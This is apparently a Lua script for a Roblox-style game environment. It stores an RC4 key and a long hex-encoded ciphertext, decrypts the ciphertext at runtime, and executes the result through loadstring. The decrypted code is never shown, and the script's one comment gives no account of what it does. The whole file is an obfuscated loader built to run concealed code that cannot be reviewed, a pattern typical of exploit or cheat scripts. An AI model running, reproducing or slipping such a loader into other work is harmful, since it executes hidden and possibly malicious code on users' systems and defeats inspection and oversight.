--[[ ⚓ El Capitan on top ]]
local k="34e8e6dac5c082593df02a584e14d5e07be4ecabeca6bcdfb1d4100cba475e34"
local d="912539ca8f19e20e83b74537db4827fa1fd676e896314a2f11c9f5da615c3bb617cc06a73c0ac568724be25bd36ec48a5ba6067e644ff9fe1f1c5c2db6f44dbba7c73facffb7fcc1546a16cbfc78af93386755076c652f953206c91ea5426c84e2ba3358a30a826f4dbde9ca3b7e1ed2786768fdfeff87e33860403821023a1dfe59ff1c8637e7b98841e8f1d18c81701cd670c0591d75bcfe84f425047d929ab9bd8330abc9f1135ad550b5e59cff1c194e48f2df74e8aabb75284bdb00172e8a6b775d1a0f4e7ab16f17c4bfb24565e3a390569d30c2a9c098bb3c53bcac09c68260afd5035225e23fbae7876720549b18ffa3cfba74b98c05327c8fffc69f2d34bd927ec54adbe4d7c85ce2d5ae4faf929825d8f0eda978035f37648f148c54e5412e2fab7c19529cdb885882f9d4a1f94a1a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
